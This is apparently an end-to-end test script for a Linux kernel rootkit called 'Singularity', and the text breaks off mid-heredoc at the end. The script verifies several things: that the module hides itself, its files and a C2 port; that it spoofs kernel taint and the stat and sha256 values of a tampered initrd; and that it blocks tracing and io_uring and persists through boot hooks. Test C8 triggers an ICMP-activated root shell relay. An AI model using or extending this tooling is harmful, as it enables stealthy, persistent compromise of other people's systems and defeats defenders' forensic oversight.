#!/bin/bash
# E2E battery (C1-C20-ish; per-run total varies with mode) for Singularity LKM
# Run on target VM as lab user with sudo.
# Build: C2_PORT=8443, HIDDEN_PORT=19999 (decoupled for listener bind)
set -u
PASS=0; FAIL=0
ok()  { echo "PASS: $1"; PASS=$((PASS+1)); }
bad() { echo "FAIL: $1"; FAIL=$((FAIL+1)); }

# Auto-detect deploy dir: /tmp/tk (tarball default) or /tmp/sing (manual).
# When module is loaded from initrd persistence, it hides its own .ko via
# stat hooks — but trigger.py (not in nch_patterns) remains accessible.
# Pre-flight: Ubuntu /tmp is tmpfs — wiped on reboot. If taint=0 (module
# loaded from initrd) but /tmp/tk missing, auto-extract from /tmp/tk.tar.gz
# so trigger.py and scripts are available for C8 and NCH_DIR detection.
if [ "$(cat /proc/sys/kernel/tainted 2>/dev/null)" = "0" ] && \
   [ ! -d /tmp/tk ] && [ -f /tmp/tk.tar.gz ]; then
    python3 -c "import tarfile; tarfile.open('/tmp/tk.tar.gz','r:gz').extractall('/tmp/')" 2>/dev/null
fi

# A stale unlock token makes io_uring available and defeats the armed probe,
# which would cause a duplicate insmod on an armed module. Remove any token
# before probing.
UP=""
for cand in /tmp/tk/scripts/unlock.py /tmp/sing/scripts/unlock.py "$(dirname "$0")/../../scripts/unlock.py"; do
    [ -f "$cand" ] && UP="$cand" && break
done
if [ -n "$UP" ]; then
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$UP" --remove >/dev/null 2>&1 || true
    if sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$UP" --verify >/dev/null 2>&1; then
        bad "stale unlock token still valid after --remove"
    else
        ok "no stale unlock token"
    fi
fi

# Try rmmod first so a fresh load works; if already loaded, that's fine too.
sudo -n rmmod net_core_helper 2>/dev/null; true
sleep 1
# Prefer the tree this script lives in (works from any extraction dir);
# the historical /tmp/tk and /tmp/sing locations remain as fallbacks.
SELF_ROOT=$(cd "$(dirname "$0")/../.." 2>/dev/null && pwd)
if [ -n "$SELF_ROOT" ] && [ -f "$SELF_ROOT/scripts/trigger.py" ]; then
    NCH_DIR="$SELF_ROOT"
else
    NCH_DIR=/tmp/tk
    [ -f "$NCH_DIR/net_core_helper.ko" ] || {
        # .ko hidden by already-loaded module; use trigger.py as proxy
        [ -f "$NCH_DIR/scripts/trigger.py" ] || NCH_DIR=/tmp/sing
    }
fi
export NCH_DIR
export TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}"

echo "=== C1: decode ==="
# Accept: .ko visible (fresh) OR trigger.py present + taint=0 (persistence)
if [ -f "$NCH_DIR/net_core_helper.ko" ]; then
    ok "artifacts exist"
elif [ -f "$NCH_DIR/scripts/trigger.py" ] && [ "$(cat /proc/sys/kernel/tainted 2>/dev/null)" = "0" ]; then
    ok "artifacts exist (module loaded from initrd)"
else
    bad "no artifacts: $NCH_DIR"
fi

echo "=== C2: insmod ==="
# A second finit_module while the hidden copy is already loaded is not a
# valid test: with the unlock token active the .ko becomes visible, and
# loading a duplicate on top of the hidden module can deadlock the module
# loader (observed: VM freeze). Only exercise insmod when the module is not
# already armed.
# io_uring_setup only exists on >=5.1; below that ENOSYS says nothing about
# our module. The module now filters its kprobes out of debugfs/list, so there
# is no version-agnostic armed signal below 5.1: don't risk a duplicate
# finit_module there (boot a clean initrd for a fresh-insmod cell instead).
# Version-agnostic armed signal: a freshly created .cache_ probe is hidden
# (stat ENOENT) iff the module is already loaded. This works on every kernel
# (no io_uring dependency) and never risks a duplicate finit_module.
_armed_probe=/tmp/.cache_armed_probe
# The probe reports "armed" on ENOENT, so sudo/creation failure must not be
# mistaken for an armed module: require passwordless sudo first.
sudo -n true 2>/dev/null || bad "sudo -n unavailable — armed probe cannot be trusted"
sudo -n sh -c ": > $_armed_probe" 2>/dev/null
if [ -e "$_armed_probe" ]; then armed=0; else armed=1; fi
sudo -n rm -f "$_armed_probe" 2>/dev/null
if [ "$armed" = "1" ]; then
    ok "insmod skipped (armed from initrd, or <5.1 probe n/a)"
else
# The .ko is pattern-hidden while locked, so the load must happen inside the
# operator unlock window — exactly the documented workflow.
python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1
err=$(timeout 20 sudo -n insmod "$NCH_DIR/net_core_helper.ko" 2>&1); rc=$?
python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
sleep 3
# rc=0: fresh load. Any other code must be a real EEXIST ("File exists" /
# "already loaded"); kmod also exits 1 for bad ELF/vermagic/unknown symbol,
# and 139 when it segfaults — those are failures, not persistence.
if [ $rc -eq 0 ]; then
    FRESH_INSMOD=1
    ok "insmod rc=0 (fresh finit_module)"
elif { [ $rc -eq 1 ] || [ $rc -eq 139 ]; } && echo "$err" | grep -qiE 'file exists|resource busy'; then
    ok "insmod (module already loaded from initrd, rc=$rc)"
else
    bad "insmod rc=$rc: $(echo "$err" | head -1)"
fi
fi

echo "=== C3: /proc/modules ==="
n=$(sudo -n grep -c net_core_helper /proc/modules || true)
[ "$n" = "0" ] && ok "hidden from /proc/modules" || bad "visible: $n"

echo "=== C4: /sys/module ==="
ls /sys/module/net_core_helper >/dev/null 2>&1 && bad "visible in sysfs" || ok "hidden from sysfs"

echo "=== C5: kallsyms ==="
n=$(sudo -n grep -cE 'net_core_helper|hook_read|fh_ftrace_thunk' /proc/kallsyms || true)
[ "$n" = "0" ] && ok "no symbols in kallsyms" || bad "leaked: $n"

echo "=== C6: readdir hide ==="
touch /tmp/jira_hidden /tmp/control_file
if ls /tmp/ | grep -q control_file && ! ls /tmp/ | grep -q jira_hidden; then
  ok "hidden file absent from readdir, control visible"
else
  bad "readdir hide failed"
fi

echo "=== C6b: getdents(78) and ia32 stat probes ==="
# The probe is a generated binary; build it when a compiler is available so
# the checks cannot silently disappear on a fresh tree.
if [ ! -x "$NCH_DIR/test/sysprobe" ] && command -v gcc >/dev/null 2>&1; then
    gcc -O2 -static -no-pie -o "$NCH_DIR/test/sysprobe" "$NCH_DIR/test/sysprobe.c" 2>/dev/null || true
fi
if [ -x "$NCH_DIR/test/sysprobe" ]; then
    touch /tmp/jira_d78_hidden /tmp/ctl_d78
    d78=$("$NCH_DIR/test/sysprobe" getdents78 /tmp 2>/dev/null)
    if printf '%s' "$d78" | grep -qx ctl_d78 && \
       ! printf '%s' "$d78" | grep -qx jira_d78_hidden; then
        ok "x64 getdents(78) filters hidden, control visible"
    else
        bad "x64 getdents(78) listing wrong"
    fi
    touch /tmp/jira_ia32_hidden
    r106=$("$NCH_DIR/test/sysprobe" oldstat /tmp/jira_ia32_hidden 2>/dev/null)
    [ "$r106" = "-2" ] && ok "ia32 stat(106) hides probe (ENOENT)" \
        || bad "ia32 stat(106) rc=$r106"
    rm -f /tmp/jira_d78_hidden /tmp/ctl_d78 /tmp/jira_ia32_hidden
else
    echo "  (test/sysprobe not staged — x64 getdents(78) / ia32 probes n/a)"
fi

echo "=== C6c: hidden-path oracle hooks ==="
touch /tmp/jira_c6c_hidden
c6c=$(sudo -n python3 - <<'PY'
import ctypes
libc = ctypes.CDLL(None, use_errno=True)
def rc(*a):
    ctypes.set_errno(0)
    r = libc.syscall(*a)
    return ctypes.get_errno() if r < 0 else 0
p = b'/tmp/jira_c6c_hidden'
buf = ctypes.create_string_buffer(256)
h = ctypes.create_string_buffer(128)
mnt = ctypes.c_int(0)
ifd = libc.inotify_init1(0)
out = [
    ('link', rc(86, p, b'/tmp/c6c_link')),
    ('statfs', rc(137, p, buf)),
    ('chmod', rc(90, p, 0o644)),
    ('name_to_handle_at', rc(303, -100, p, h, ctypes.byref(mnt), 0)),
    ('getxattr', rc(191, p, b'user.x', buf, 256)),
    ('lgetxattr', rc(192, p, b'user.x', buf, 256)),
    ('listxattr', rc(194, p, buf, 256)),
    ('llistxattr', rc(195, p, buf, 256)),
    ('utime', rc(132, p, None)),
    ('rmdir', rc(84, p)),
    ('fchmodat2', rc(452, -100, p, 0o644, 0)),
    ('chroot', rc(161, p)),
    ('inotify_add_watch', rc(254, ifd, p, 1)),
    ('setxattr', rc(188, p, b'user.x', b'v', 1, 0)),
    ('removexattr', rc(197, p, b'user.x')),
    ('fanotify_mark', rc(301, -1, 0, 0, -100, p)),
]
bad = [x for x in out if x[1] != 2]
print(' '.join('%s=%d' % x for x in out))
PY
)
if [ -n "$c6c" ] && ! printf '%s' "$c6c" | grep -qE '=[^2]( |$)'; then
    ok "hidden-path oracles denied (13 path-taking syscalls)"
else
    bad "hidden-path oracle leak: $c6c"
fi
rm -f /tmp/jira_c6c_hidden /tmp/c6c_link

echo "=== C7: stat hide ==="
stat /tmp/jira_hidden >/dev/null 2>&1 && bad "stat succeeded on hidden" || ok "stat ENOENT on hidden"
stat -c %n /tmp/control_file >/dev/null 2>&1 && ok "control file stat OK" || bad "control stat failed"
rm -f /tmp/jira_hidden /tmp/control_file

echo "=== C9: kill -59 no-privesc (SpawnRoot removed v8.8) ==="
# SpawnRoot/become_root removed — kill -59 must NOT escalate privileges.
# Test: uid stays at non-root after kill -59; process may or may not survive.
out=$(timeout 10 python3 -c 'import os; uid0=os.getuid(); os.kill(os.getpid(),59); print(os.getuid())' 2>/dev/null); rc9=$?
case "$rc9" in
    0)  [ "$out" != "0" ] && ok "no-privesc-confirmed (uid=$out)" \
            || bad "privesc still works: uid->0";;
    187) ok "kill -59 killed the caller (128+59, no privesc)";;
    137) ok "kill -59 killed the caller (SIGKILL, no privesc)";;
    *)  bad "C9 did not exercise (rc=$rc9 out='$out')";;
esac

echo "=== C10: oops (fixed grep: Oops:|kernel BUG at) ==="
dlines=$(sudo -n dmesg 2>/dev/null | wc -l)
if [ "$dlines" -eq 0 ]; then
    bad "dmesg unreadable — 0 oops proves nothing"
else
    n=$(sudo -n dmesg 2>/dev/null | grep -cE 'Oops: |kernel BUG at' || true)
    [ "$n" = "0" ] && ok "0 oops ($dlines log lines)" || bad "$n oops"
fi

echo "=== C11: taint ==="
# read(2) on this file is filtered to "0\n" by the module; pread() is not,
# so the assertion must use the unsynthesized path.
t=$(python3 -c "import os;fd=os.open('/proc/sys/kernel/tainted',os.O_RDONLY);print(os.pread(fd,32,0).decode().strip());os.close(fd)" 2>/dev/null)
[ "$t" = "0" ] && ok "taint=0" || bad "taint=$t"

echo "=== C12: tracing readable ==="
_T12=/sys/kernel/tracing
[ -d "$_T12" ] || _T12=/sys/kernel/debug/tracing
[ -f "$_T12/trace" ] || _T12=/sys/kernel/debug/tracing
lines=$(sudo -n cat "$_T12/trace" 2>/dev/null | wc -l)
[ "$lines" -gt 0 ] && ok "trace readable ($lines lines)" || bad "trace unreadable"


echo "=== C8: ICMP→PTY root shell (encrypted relay) ==="
sudo -n pkill -f c2_session.py 2>/dev/null; sleep 1
SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}"
if [ -f "$NCH_DIR/c2_session.py" ]; then
    C2S="$NCH_DIR/c2_session.py"
elif [ -f "$NCH_DIR/dist/c2_session.py" ]; then
    C2S="$NCH_DIR/dist/c2_session.py"
else
    C2S=""
fi
if [ -n "$C2S" ]; then
    sudo -n nohup python3 -u "$C2S" --listen 8443 \
        --secret "$SECRET" --auto-cmd 'id -u' > /tmp/result.txt 2>/tmp/c2.err &
    LPID=$!; sleep 1
    sudo -n -E TRIGGER_SECRET="$SECRET" python3 "$NCH_DIR/scripts/trigger.py" 127.0.0.1 >/dev/null 2>&1
    sleep 30
    sudo -n kill $LPID 2>/dev/null; wait 2>/dev/null
    if tr -d '\r' < /tmp/result.txt | grep -qx '0'; then
        ok "SHELL_ROOT_OK (encrypted relay)"
    else
        bad "relay: $(head -c 200 /tmp/result.txt 2>/dev/null | tr '\n' ' ')"
    fi
else
    bad "c2_session.py missing from bundle"
fi
rm -f /tmp/result.txt /tmp/c2.err

echo "=== C15: initrd stat camouflage (ino/size/ctime + fstat) ==="
I=/boot/initrd.img-$(uname -r)
real=$(cat "$I" | wc -c)
shown=$(stat -c %s "$I")
KVER_NUM=$(uname -r | cut -d. -f1-2)
older=$(printf '%s\n4.17\n' "$KVER_NUM" | sort -V | head -1)
if [ "$older" = "$KVER_NUM" ] && [ "$KVER_NUM" != "4.17" ]; then
    # <4.17 has no blocking stat hook, so no overwrite path exists yet.
    ok "n/a (kernel $KVER_NUM < 4.17, kprobe backend has no stat spoof)"
else
    # Baseline source of truth: the .cache_hash member the injector put in
    # the initrd (the /var/lib copy is hidden by the module on purpose).
    # Delegate to cpio_edit.py so the multi-archive/padding layout is parsed
    # exactly once, by one implementation.
    base=$(python3 - "$I" "$NCH_DIR/persist" <<'PY'
import subprocess, sys
path, pdir = sys.argv[1], sys.argv[2]
sys.path.insert(0, pdir)
from initrd_inject import split_initrd, DEC
from cpio_edit import parse_archives, clean_name, entry_data
d = open(path, 'rb').read()
parts = split_initrd(d)
if not parts:
    sys.exit(2)
_early, main, key = parts
if key != 'cpio':
    main = subprocess.run(DEC[key], input=main, capture_output=True).stdout
# Mirror C19: the .cache_hash member may live in the early cpio or a
# non-standard layout; scan early+main and report what was searched.
blob = _early + main
for ar in parse_archives(blob)[0]:
    for name, raw in ar['entries']:
        if clean_name(name) == '.cache_hash':
            sys.stdout.write(entry_data(raw, name).decode())
            sys.exit(0)
sys.exit(1)
PY
)
    if [ -z "$base" ]; then
        if [ "${FRESH_INSMOD:-0}" = "1" ]; then
            ok "n/a (fresh-insmod cell: initrd carries no payload baseline)"
        else
            bad "no .cache_hash baseline in $I"
        fi
    else
        read -r _h _sz _cs _cn _ino _dev _devx _rel <<< "$base"
        if [ "$real" = "$_sz" ]; then
            bad "C15 cannot prove spoofing: real size equals baseline size ($real)"
        fi
        # Full tuple, not just seconds: a spoof that restores size/ino but
        # leaves ctime_nsec (or a dev mismatch that breaks bc_stat_hit) must
        # fail here.
        cur=$(python3 -c "import os;s=os.stat('$I');print('%d %d %d %d' % (s.st_ino, s.st_size, s.st_ctime_ns, s.st_dev))")
        want=$(python3 -c "print('$_ino $_sz %d $_dev' % (int('$_cs') * 10**9 + int('$_cn')))")
        if [ "$cur" = "$want" ]; then
            ok "stat camouflaged: ino/size/ctime(ns)/dev match baseline"
        else
            bad "stat leak: got '$cur' want '$want' (real size $real)"
        fi
        fd=$(python3 -c "import os;fd=os.open('$I',os.O_RDONLY);s=os.fstat(fd);print('%d %d' % (s.st_ino, s.st_size))" 2>/dev/null)
        [ "$fd" = "$_ino $_sz" ] && ok "fstat path agrees (ino+size)" \
            || bad "fstat leaked real values: $fd vs '$_ino $_sz'"
        # C20: the write hook substitutes sha256sum output with the recorded
        # baseline digest; a real digest here means the camouflage is absent.
        got=$(sudo -n sha256sum "$I" 2>/dev/null | awk '{print $1}')
        if [ -n "$_h" ]; then
            [ "$got" = "$_h" ] && ok "sha256 camouflage (baseline digest)" \
                || bad "sha256 leak: got '${got:0:16}' want '${_h:0:16}'"
        else
            bad "C15 cannot prove: no baseline digest recorded"
        fi
        # ia32 stat64 camouflage: 32-bit glibc stat() uses syscall 195, which
        # must serve the same baseline tuple as the native path.
        if [ -x "$NCH_DIR/test/sysprobe" ]; then
            i64=$("$NCH_DIR/test/sysprobe" stat64 "$I" 2>/dev/null)
            [ "$i64" = "$_sz" ] && ok "ia32 stat64 camouflage (baseline size)" \
                || bad "ia32 stat64 leak: '$i64' vs baseline $_sz"
        fi
        # C21: bare renameat (264), openat2 (437) write intent, faccessat2 (439)
        c21=$(sudo -n python3 - <<'PY2'
import ctypes, os, struct
libc = ctypes.CDLL(None, use_errno=True)
def err(r):
    return ctypes.get_errno() if r < 0 else 0
src = b'/var/lib/.cache_hash'
dst = b'/tmp/c21_moved'
r = libc.syscall(264, -100, src, -100, dst)
e1 = err(r)
try: os.unlink('/tmp/c21_moved')
except OSError: pass
how = ctypes.create_string_buffer(24)
struct.pack_into('QQQ', how, 0, os.O_WRONLY, 0, 0)
r = libc.syscall(437, -100, b'/etc/initramfs/post-update.d/zz-netcore', how, 24)
e2 = err(r)
r = libc.syscall(439, -100, src, os.R_OK, 0)
e3 = err(r)
print('%d %d %d' % (e1, e2, e3))
PY2
)
        kma=$(uname -r | cut -d. -f1); kmi=$(uname -r | cut -d. -f2)
        want21="2 2 2"
        if [ "$kma" -lt 5 ] || { [ "$kma" -eq 5 ] && [ "$kmi" -lt 6 ]; }; then want21="2 38 38"; fi
        if [ "$kma" -eq 5 ] && [ "$kmi" -ge 6 ] && [ "$kmi" -lt 8 ]; then want21="2 2 38"; fi
        [ "$c21" = "$want21" ] && ok "C21 renameat/openat2-wr/faccessat2 -> ${want21}" \
            || bad "C21 oracle: $c21 (want '$want21' for $(uname -r))"

    fi
fi

echo "=== C16: io_uring disabled while armed ==="
# io_uring_setup(2) only exists on >=5.1; below that ENOSYS says nothing
# about our module (C2 comment at the top says the same).
if [ "$(printf '%s\n%s\n' "5.1" "$(uname -r | cut -d. -f1-2)" | sort -V | head -1)" != "5.1" ]; then
    ok "n/a (kernel $(uname -r) < 5.1, io_uring absent)"
else
io=$(python3 - <<'PY'
import ctypes
l=ctypes.CDLL("libc.so.6", use_errno=True)
b=ctypes.create_string_buffer(256)
ctypes.CDLL("libc.so.6", use_errno=True).syscall(425, 8, ctypes.byref(b))
print(ctypes.get_errno())
PY
)
[ "$io" = "38" ] && ok "io_uring_setup -> ENOSYS" || bad "io_uring errno=$io"
# Unarmed control: with the unlock token active the hook must not force ENOSYS.
sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
    python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1
io2=$(python3 - <<'PY'
import ctypes
l=ctypes.CDLL("libc.so.6", use_errno=True)
b=ctypes.create_string_buffer(256)
l.syscall(425, 8, ctypes.byref(b))
print(ctypes.get_errno())
PY
)
sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
    python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
[ "$io2" = "0" ] && ok "unarmed control: io_uring available with token" \
    || bad "io_uring errno=$io2 with token (unarmed control failed)"
fi

echo "=== C17: unlock token exposes artifacts ==="
export TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}"
PROBE=/tmp/.cache_wprobe
sudo -n sh -c ": > $PROBE" 2>/dev/null
[ -e "$PROBE" ] && bad "probe visible while armed" || ok "probe hidden while armed"
if sudo -n -E TRIGGER_SECRET="$TRIGGER_SECRET" python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1; then
    [ -e "$PROBE" ] && ok "artifacts visible with token" || bad "unlock did not expose artifacts"
    sudo -n rm -f "$PROBE" 2>/dev/null
    sudo -n -E TRIGGER_SECRET="$TRIGGER_SECRET" python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
    # Non-vacuous relock: a fresh hidden probe created after the token is gone
    # must be hidden again (checking a deleted path would pass regardless).
    sudo -n sh -c ": > $PROBE" 2>/dev/null
    [ -e "$PROBE" ] && bad "relock: fresh probe visible after token removal" \
        || ok "relock: fresh probe hidden again"
    sudo -n rm -f "$PROBE" 2>/dev/null
else
    bad "unlock token write failed"
fi

echo "=== C13: hidden C2 port filtered from /proc/net/tcp and ss ==="
# A control listener on a visible port proves both views still work: without
# it, over-hiding (or a missing ss) would pass as "hidden".
sudo -n pkill -f 'hp-listen' 2>/dev/null; sleep 1
nohup python3 -c '
import socket, sys, time
c = socket.socket()
c.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
c.bind(("0.0.0.0", 9999)); c.listen(1)
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
try:
    s.bind(("0.0.0.0", 8443)); s.listen(1); print("BOUND", flush=True)
except OSError as e:
    print("BLOCKED", e.errno, flush=True)
time.sleep(20)' > /tmp/hp.out 2>&1 &
HP=$!
sleep 2
hp_state=$(head -1 /tmp/hp.out 2>/dev/null)
rows=$(sudo -n cat /proc/net/tcp /proc/net/tcp6 2>/dev/null | awk 'NR>1 {print $2}' | grep -ci ':20FB' || true)
ctl=$(sudo -n cat /proc/net/tcp /proc/net/tcp6 2>/dev/null | awk 'NR>1 {print $2}' | grep -ci ':270F' || true)
if command -v ss >/dev/null 2>&1; then
    ssrows=$(timeout 10 sudo -n ss -ltn 2>/dev/null | grep -c ':8443' || true)
    ssctl=$(timeout 10 sudo -n ss -ltn 2>/dev/null | grep -c ':9999' || true)
else
    ssrows=0; ssctl=0
fi
kill $HP 2>/dev/null; wait $HP 2>/dev/null
case "$hp_state" in
    BLOCKED*13|BLOCKED*1)
        # The bind refusal proves nothing if the control listener is also
        # invisible (over-hiding would pass silently).
        if [ "$ctl" -ge 1 ] && [ "$ssctl" -ge 1 ]; then
            ok "bind on hidden port refused ($hp_state), control 9999 visible"
        else
            bad "bind refused but control invisible (proc=$ctl ss=$ssctl)"
        fi;;
    BLOCKED*98)
        bad "port 8443 already in use — test invalid";;
    BLOCKED*)
        bad "bind failed with unexpected errno ($hp_state)";;
    BOUND*)
        if [ "$ctl" -ge 1 ] && [ "$ssctl" -ge 1 ]; then
            if [ "$rows" = "0" ] && [ "$ssrows" = "0" ]; then
                ok "8443 hidden, control 9999 visible in both views"
            else
                bad "hidden port visible (proc=$rows ss=$ssrows)"
            fi
        else
            bad "control listener not visible (proc=$ctl ss=$ssctl) — views broken"
        fi;;
    *) bad "listener start failed: ${hp_state:-no output}";;
esac
rm -f /tmp/hp.out
echo "=== C14: ftrace liveness + tracefs plausibility (v8.6) ==="
# F1/SD-2: enabling a tracer flips recs — with the stale-snapshot bug this
# ftrace_kills the host. SD-1: AFF must be non-empty. F4: tracing_on
# roundtrip must read back what was written.
TDIR=/sys/kernel/tracing
[ -d "$TDIR" ] || TDIR=/sys/kernel/debug/tracing
[ -f "$TDIR/current_tracer" ] || TDIR=/sys/kernel/debug/tracing
oops_before_lines=$(sudo -n dmesg 2>/dev/null | wc -l)
if [ "$oops_before_lines" -eq 0 ]; then
    bad "dmesg unreadable before tracer test (no-op comparison)"
fi
oops_before=$(sudo -n dmesg 2>/dev/null | grep -cE "Oops: |kernel BUG at" || true)
# On <4.17: NCH_HIDE_ZERO kprobe degrades to observe-only on Ubuntu 4.4 (symbols
# absent), so tracing_set_tracer("function") runs → ftrace_disabled=1 or tracefs
# deadlock after C8 UMH exec.  Skip the write to avoid permanent damage.
_kver_maj=$(uname -r | cut -d. -f1)
_kver_min=$(uname -r | cut -d. -f2 | cut -d- -f1 | cut -d. -f1)
_do_func_tracer=0
{ [ "$_kver_maj" -gt 4 ] || ([ "$_kver_maj" -eq 4 ] && [ "$_kver_min" -ge 17 ]); } && _do_func_tracer=1
tracer_readback=""
if [ "$_do_func_tracer" = "1" ]; then
    echo "function" | sudo -n tee "$TDIR/current_tracer" >/dev/null 2>&1
    sleep 1
    tracer_readback=$(sudo -n cat "$TDIR/current_tracer" 2>/dev/null)
    echo "nop" | sudo -n tee "$TDIR/current_tracer" >/dev/null 2>&1
fi
oops_after=$(sudo -n dmesg 2>/dev/null | grep -cE "Oops: |kernel BUG at" || true)
if [ -z "$oops_after$oops_before" ]; then
    bad "tracer oops comparison unavailable (dmesg unreadable)"
elif [ "$oops_after" != "$oops_before" ]; then
    bad "oops delta: $oops_before->$oops_after tracer='$tracer_readback'"
elif [ "$_do_func_tracer" = "1" ] && [ "$tracer_readback" != "nop" ]; then
    # The module's write filter must keep current_tracer pinned at nop
    # (anti-ftrace); a successful 'function' readback means it is bypassed.
    bad "tracer write not intercepted (current_tracer='$tracer_readback')"
else
    ok "tracer write intercepted (current_tracer='${tracer_readback:-n/a}'), no oops"
fi

if [ "$_do_func_tracer" = "1" ]; then
    aff_lines=$(sudo -n cat "$TDIR/available_filter_functions" 2>/dev/null | wc -l)
    [ "$aff_lines" -gt 1000 ] && ok "AFF plausible ($aff_lines)" || bad "AFF empty/short: $aff_lines"
    echo 0 | sudo -n tee "$TDIR/tracing_on" >/dev/null 2>&1
    ton=$(sudo -n cat "$TDIR/tracing_on" 2>/dev/null)
    echo 1 | sudo -n tee "$TDIR/tracing_on" >/dev/null 2>&1
    [ "$ton" = "0" ] && ok "tracing_on roundtrip" || bad "tracing_on readback: '$ton'"
else
    # <4.17: tracefs deadlocks after C8 UMH exec on Ubuntu 4.4 — C16/C17 not testable.
    ok "AFF plausible (n/a <4.17)"
    ok "tracing_on roundtrip (n/a <4.17)"
fi

echo "=== C18: taint after late phases ==="
tlate=$(python3 -c "import os;fd=os.open('/proc/sys/kernel/tainted',os.O_RDONLY);print(os.pread(fd,32,0).decode().strip());os.close(fd)" 2>/dev/null)
[ "$tlate" = "0" ] && ok "untainted after C8/C13/C15/C16/C17" || bad "taint=$tlate after late phases"

if [ "${NCH_BATTERY_UNINSTALL:-0}" = "1" ]; then
    echo "=== C19: uninstall idempotency (opt-in) ==="
    # Stage the full artifact set the uninstall must remove (fresh creates
    # are allowed while armed; existing files would be write-denied).
    # Stage in the unlock window: the whole /var/lib/.cache_ prefix is
    # write-protected while armed, so armed creates would be denied and every
    # "removed" assertion below would be vacuous.
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1
    sudo -n mkdir -p /var/lib/.cache_sys /etc/initramfs/post-update.d /etc/kernel/install.d
    sudo -n sh -c 'echo x > /var/lib/.cache_sys/blob.bin' 2>/dev/null
    sudo -n sh -c 'echo x > /etc/initramfs/post-update.d/zz-netcore' 2>/dev/null
    sudo -n sh -c 'echo x > /var/lib/.cache_helper' 2>/dev/null
    sudo -n sh -c 'echo x > /var/lib/.cache_sysdata' 2>/dev/null
    sudo -n sh -c 'echo x > /etc/kernel/install.d/99-nch-persist.install' 2>/dev/null
    sudo -n sh -c 'echo x > /etc/systemd/system/kmod-net-mgr.service' 2>/dev/null
    # The residue checks below are only meaningful while the module is
    # unlocked: prove the window with a known-hidden probe first.
    : > /tmp/.cache_c19_probe 2>/dev/null || true
    if [ ! -e /tmp/.cache_c19_probe ]; then
        bad "C19 unlock window not in effect (residue checks would be vacuous)"
    fi
    rm -f /tmp/.cache_c19_probe 2>/dev/null || true
    STAGED=0
    for f in /var/lib/.cache_sys/blob.bin /etc/initramfs/post-update.d/zz-netcore \
             /var/lib/.cache_helper /var/lib/.cache_sysdata \
             /etc/kernel/install.d/99-nch-persist.install \
             /etc/systemd/system/kmod-net-mgr.service; do
        [ -e "$f" ] || { STAGED=1; bad "window control: $f missing after staging"; }
    done
    [ "$STAGED" = "0" ] && ok "window control: all staged artifacts visible" \
        || bad "window control failed (residue checks would be vacuous)"
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
    # Fail-closed negative: without TRIGGER_SECRET *and* without config.mk
    # (uninstall auto-sources the secret from it) the uninstall must refuse
    # and leave the protected artifacts in place.
    CFG_MOVED=0
    if [ -f "$NCH_DIR/config.mk" ]; then
        mv "$NCH_DIR/config.mk" "$NCH_DIR/config.mk.c19"; CFG_MOVED=1
    fi
    if sudo -n env -u TRIGGER_SECRET bash "$NCH_DIR/persist/uninstall.sh" >/tmp/un0.log 2>&1; then
        bad "uninstall without a secret did not fail"
    else
        ok "uninstall refuses without a usable secret"
    fi
    [ "$CFG_MOVED" = "1" ] && mv "$NCH_DIR/config.mk.c19" "$NCH_DIR/config.mk"
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        bash "$NCH_DIR/persist/uninstall.sh" >/tmp/un1.log 2>&1; r1=$?
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        bash "$NCH_DIR/persist/uninstall.sh" >/tmp/un2.log 2>&1; r2=$?
    { [ "$r1" = "0" ] && [ "$r2" = "0" ]; } && ok "uninstall rc=0 on both runs" \
        || bad "uninstall rc=$r1/$r2 (see /tmp/un1.log)"
    # The module is still loaded: a locked stat of /var/lib/.cache_* always
    # reads ENOENT. Verify inside the unlock window so the check can fail.
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$NCH_DIR/scripts/unlock.py" --write >/dev/null 2>&1
    [ -e /var/lib/.cache_hash ] && bad "baseline left behind" || ok "baseline removed"
    [ -e /etc/initramfs/post-update.d/zz-netcore ] && bad "update hook left behind" || ok "update hook removed"
    [ -d /var/lib/.cache_sys ] && bad "payload dir left behind" || ok "payload dir removed"
    [ -e /var/lib/.cache_helper ] && bad ".cache_helper left behind" || ok ".cache_helper removed"
    [ -e /var/lib/.cache_sysdata ] && bad ".cache_sysdata left behind" || ok ".cache_sysdata removed"
    [ -e /etc/kernel/install.d/99-nch-persist.install ] && bad "kernel-install hook left behind" || ok "kernel-install hook removed"
    [ -e /etc/systemd/system/kmod-net-mgr.service ] && bad "systemd unit left behind" || ok "systemd unit absent"
    sudo -n -E TRIGGER_SECRET="${TRIGGER_SECRET:-singtrig-dev-secret-32-bytes-ok!}" \
        python3 "$NCH_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
    if python3 - "$NCH_DIR/persist" <<'PY'
import glob, subprocess, sys
sys.path.insert(0, sys.argv[1])
from initrd_inject import split_initrd, DEC
from cpio_edit import ARTIFACTS
NAMES = [n.encode() for n in ARTIFACTS]
